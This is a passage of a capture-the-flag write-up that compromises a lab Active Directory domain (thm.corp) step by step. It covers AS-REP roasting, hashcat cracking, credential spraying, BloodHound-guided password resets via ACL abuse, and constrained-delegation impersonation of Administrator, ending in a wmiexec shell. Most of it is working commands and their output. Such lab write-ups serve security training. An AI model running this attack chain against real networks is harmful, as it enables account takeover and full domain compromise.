SMB         10.49.189.100   445    HAYSTACK         553: THM\RAS and IAS Servers (SidTypeAlias)
SMB         10.49.189.100   445    HAYSTACK         571: THM\Allowed RODC Password Replication Group (SidTypeAlias)
SMB         10.49.189.100   445    HAYSTACK         572: THM\Denied RODC Password Replication Group (SidTypeAlias)
SMB         10.49.189.100   445    HAYSTACK         1008: THM\HAYSTACK$ (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1109: THM\DnsAdmins (SidTypeAlias)
SMB         10.49.189.100   445    HAYSTACK         1110: THM\DnsUpdateProxy (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         1111: THM\3091731410SA (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1112: THM\ERNESTO_SILVA (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1113: THM\TRACY_CARVER (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1114: THM\SHAWNA_BRAY (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1115: THM\CECILE_WONG (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1116: THM\CYRUS_WHITEHEAD (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1117: THM\DEANNE_WASHINGTON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1118: THM\ELLIOT_CHARLES (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1119: THM\MICHEL_ROBINSON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1120: THM\MITCHELL_SHAW (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1121: THM\FANNY_ALLISON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1122: THM\JULIANNE_HOWE (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1123: THM\ROSLYN_MATHIS (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1124: THM\DANIEL_CHRISTENSEN (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1125: THM\MARCELINO_BALLARD (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1126: THM\CRUZ_HALL (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1127: THM\HOWARD_PAGE (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1128: THM\STEWART_SANTANA (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1130: THM\LINDSAY_SCHULTZ (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1131: THM\TABATHA_BRITT (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1132: THM\RICO_PEARSON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1133: THM\DARLA_WINTERS (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1134: THM\ANDY_BLACKWELL (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1135: THM\LILY_ONEILL (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1136: THM\CHERYL_MULLINS (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1137: THM\LETHA_MAYO (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1138: THM\HORACE_BOYLE (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1139: THM\CHRISTINA_MCCORMICK (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1141: THM\3811465497SA (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1142: THM\MORGAN_SELLERS (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1143: THM\MARION_CLAY (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1144: THM\3966486072SA (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1146: THM\TED_JACOBSON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1147: THM\AUGUSTA_HAMILTON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1148: THM\TREVOR_MELTON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1149: THM\LEANN_LONG (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1150: THM\RAQUEL_BENSON (SidTypeUser)
SMB         10.49.189.100   445    HAYSTACK         1151: THM\AN-173-distlist1 (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         1152: THM\Gu-gerardway-distlist1 (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         1154: THM\CH-ecu-distlist1 (SidTypeGroup)
SMB         10.49.189.100   445    HAYSTACK         1156: THM\AUTOMATE (SidTypeUser)

```

```
└─# nano temp.txt

└─# cat temp.txt | grep sidtypeuser -i > temp2.txt

└─# cat temp2.txt | cut -d '\' -f 2 | cut -d ' ' -f 1 > users.txt

└─# rm temp2.txt temp.txt
```

* I ran `impacket-GetNPUsers` to get `asrep` hashes

```
impacket-GetNPUsers thm.corp/'':'' -dc-ip 10.49.189.100 -usersfile users.txt -format hashcat
```

![finding asreproastable users](<../.gitbook/assets/image 3 (13).png>)

## Access as TABATHA\_BRITT

* I only able to crack one hash from those asrep hashes

```
hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt -O
```

```
└─# hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt -O
hashcat (v8.1.0) starting

nvmlDeviceGetFanSpeed(): Not Supported

CUDA API (CUDA 13.2)
====================
* Device #01: NVIDIA GeForce RTX 5060 Laptop GPU, 6676/7702 MB, 26MCU

OpenCL API (OpenCL 3.0 CUDA 13.2.88)
====================================
- Platform #01: NVIDIA CUDA [NVIDIA Corporation]
  * Device #02: NVIDIA GeForce RTX 5060 Laptop GPU, skipped

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG)
===================================================================================================================
- Platform #02: Portable Computing Language [The pocl project]
  * Device #03: cpu-skylake-avx512-AMD Ryzen 9 8940HX with Radeon Graphics, skipped

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 31
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 51

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344392
* Bytes.....: 139921507

Hashes: 3 digests; 3 unique digests, 3 unique salts
Bitmaps: 13 bits, 8192 entries, 0x00001fff mask, 32768 bytes
Rules: 1

Optimizers applied:
* Optimized-Kernel
* Zero-Byte
* Not-Iterated

Watchdog: Temperature abort trigger set to 90c

Cracked hashes are saved to the potfile /root/.local/share/hashcat/hashcat.potfile

Host memory allocated for this attack: 586 MB (8194 MB free)

$krb5asrep$23$TABATHA_BRITT@THM.CORP:<REDACTED>:<REDACTED>
Approaching final keyspace - workload adjusted.

Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: asrep.hash
Time.Started.....: Wed Dec 30 22:36:08 2026 (0 secs)
Time.Estimated...: Wed Dec 30 22:36:08 2026 (0 secs)
Kernel.Feature...: Optimized Kernel (password length 0-31 bytes)
Guess.Base.......: Feed (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 67900.3 kH/s (1.20ms) @ Accel:1024 Loops:1 Thr:32 Vec:1
Recovered........: 1/3 (33.33%) Digests, 1 (33.33%) new, 1/3 (33.33%) Salts
Remaining........: 2 (66.67%) Digests, 2 (66.67%) Salts
Recovered/Time...: CUR:1,1,1 EST:N/A,N/A,N/A (Min,Hour,Day)
Progress.........: 43033176/43033176 (100.00%)
Rejected.........: 9303/43033176 (0.02%)
Restore.Point....: 14344392/14344392 (100.00%), Salt:3/3
Restore.Sub......: #01:0/0
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: 0876979809 -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#01.: Temp: 55c Util: 34% Core:1882MHz Mem:12001MHz Bus:8x5

Started: Wed Dec 30 22:36:07 2026
Stopped: Wed Dec 30 22:36:08 2026
```

* I used `nxcspray` to enumerate services with the `creds` of `TABATHA_BRITT`

```
└─# nxcspray winrm,smb,rdp 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>"
[+] Spraying protocol: winrm
    -> Target: 10.49.189.100
WINRM       10.49.189.100   5985   HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 (name:HAYSTACK) (domain:thm.corp)
WINRM       10.49.189.100   5985   HAYSTACK         [-] thm.corp\TABATHA_BRITT:<REDACTED>
[+] Spraying protocol: smb
    -> Target: 10.49.189.100
SMB         10.49.189.100   445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.49.189.100   445    HAYSTACK         [+] thm.corp\TABATHA_BRITT:<REDACTED>
[+] Spraying protocol: rdp
    -> Target: 10.49.189.100
RDP         10.49.189.100   3389   HAYSTACK         [*] Windows 10 or Windows Server 2016 Build 17763 (name:HAYSTACK) (domain:thm.corp) (nla:True)
RDP         10.49.189.100   3389   HAYSTACK         [+] thm.corp\TABATHA_BRITT:<REDACTED> (Pwn3d!)
```

* We found that we `rdp` into the system

```
xfreerdp3 /v:10.49.189.100 /u:TABATHA_BRITT /p:"<REDACTED>"
```

* I didn’t find anything useful from the `machine`

### Bloodhound Enumeration

* I used creds of `TABATHA_BRITT` to download bloodhound data

```
nxc ldap 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>" --bloodhound -c all --dns-server 10.49.189.100 -d thm.corp
```

```
└─# nxc ldap 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>" --bloodhound -c all --dns-server 10.49.189.100 -d thm.corp
LDAP        10.49.189.100   389    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 (name:HAYSTACK) (domain:thm.corp) (signing:None) (channel binding:No TLS cert)
LDAP        10.49.189.100   389    HAYSTACK         [+] thm.corp\TABATHA_BRITT:<REDACTED>
LDAP        10.49.189.100   389    HAYSTACK         Resolved collection methods: session, container, trusts, dcom, acl, psremote, group, localadmin, objectprops, rdp
LDAP        10.49.189.100   389    HAYSTACK         Done in 0M 23S
LDAP        10.49.189.100   389    HAYSTACK         Compressing output into /root/.nxc/logs/HAYSTACK_10.49.189.100_2026-12-30_230420_bloodhound.zip

```

```
mv /root/.nxc/logs/HAYSTACK_10.49.189.100_2026-12-30_230420_bloodhound.zip .
```

![TABATHA\_BRITT has GenericAll permissions over two users SHAWNA\_BRAY and RAQUEL\_BENSON](<../.gitbook/assets/image 4 (11).png>)

* We see that `TABATHA_BRITT` has `GenericAll` permissions over two users

1. SHAWNA\_BRAY
2. RAQUEL\_BENSON

* I used `bloody-ad` to change their passwords using `TABATHA_BRITT` creds

```
bloodyad --host 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>" set password SHAWNA_BRAY 'P@$$word!'
```

```
└─# bloodyad --host 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>" set password SHAWNA_BRAY 'P@$$word!'
[+] Password changed successfully!
```

```
bloodyad --host 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>" set password RAQUEL_BENSON 'P@$$word!'
```

```
└─# bloodyad --host 10.49.189.100 -u TABATHA_BRITT -p "<REDACTED>" set password RAQUEL_BENSON 'P@$$word!'
[+] Password changed successfully!
```

* `SHAWNA_BRAY` has `ForceChangePassword` over `CRUZ_HALL`
* I use `bloody-ad` to change `CRUZ_HALL` password `SHAWNA_BRAY` creds

![SHAWNA\_BRAY has ForceChangePassword over CRUZ\_HALL](<../.gitbook/assets/image 5 (11).png>)

```
bloodyad --host 10.49.189.100 -u SHAWNA_BRAY -p 'P@$$word!' set password CRUZ_HALL 'P@$$word!'
```

```
└─# bloodyad --host 10.49.189.100 -u SHAWNA_BRAY -p 'P@$$word!' set password CRUZ_HALL 'P@$$word!'
[+] Password changed successfully!
```

* The user `CRUZ_HALL` has `GenericWrite` permissions over `DARLA_WINTERS`

![CRUZ\_HALL has GenericWrite permissions over DARLA\_WINTERS](<../.gitbook/assets/image 6 (8).png>)

CRUZ\_HALL has GenericWrite permissions over DARLA\_WINTERS

* I use `bloody-ad` again to change `DARLA_WINTERS` password using creds of `CRUZ_HALL`

```
└─# bloodyad --host 10.49.189.100 -u CRUZ_HALL -p 'P@$$word!' set password DARLA_WINTERS 'P@$$word!'
```

```
└─# bloodyad --host 10.49.189.100 -u CRUZ_HALL -p 'P@$$word!' set password DARLA_WINTERS 'P@$$word!'
[+] Password changed successfully!
```

* The user `DARLA_WINTERS` can delegate to `cifs` service which is `SMB` to the machine `Haystack.thm.corp` which is the `DC`

![DARLA\_WINTERS Bloodhound description](<../.gitbook/assets/image 7 (6).png>)

## Access as Administrator

* Since we have `constrained delegation` with the user `DARLA_WINTERS` we can `impersonate` administrator over the service `cifs/HayStack.thm.corp`

{% hint style="info" %}
Never use the first field from bloodhound description as the spn name `cifs/HayStack.thm.corp/thm.corp` this is wrong and gives errors in ccache and in wmiexec etc;
{% endhint %}

```
impacket-getST -impersonate Administrator -spn cifs/HayStack.thm.corp thm.corp/DARLA_WINTERS
```

```
└─# impacket-getST -impersonate Administrator -spn cifs/HayStack.thm.corp thm.corp/DARLA_WINTERS
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Password:
[-] CCache file is not found. Skipping...
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_HayStack.thm.corp@THM.CORP.ccache
```

```
export KRB5CCNAME=Administrator@cifs_HayStack.thm.corp@THM.CORP.ccache
```

### Root.txt

```
impacket-wmiexec -k -no-pass -target-ip 10.49.189.100 Administrator@HayStack.thm.corp
```

```
└─# impacket-wmiexec -k -no-pass -target-ip 10.49.189.100 Administrator@HayStack.thm.corp
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] SMBv3.0 dialect used
[!] Launching semi-interactive shell - Careful what you execute
[!] Press help for extra shell commands
C:\>whoami
thm\administrator

C:\>type C:\Users\Administrator\Desktop\root.txt
<REDACTED>
C:\>exit
```
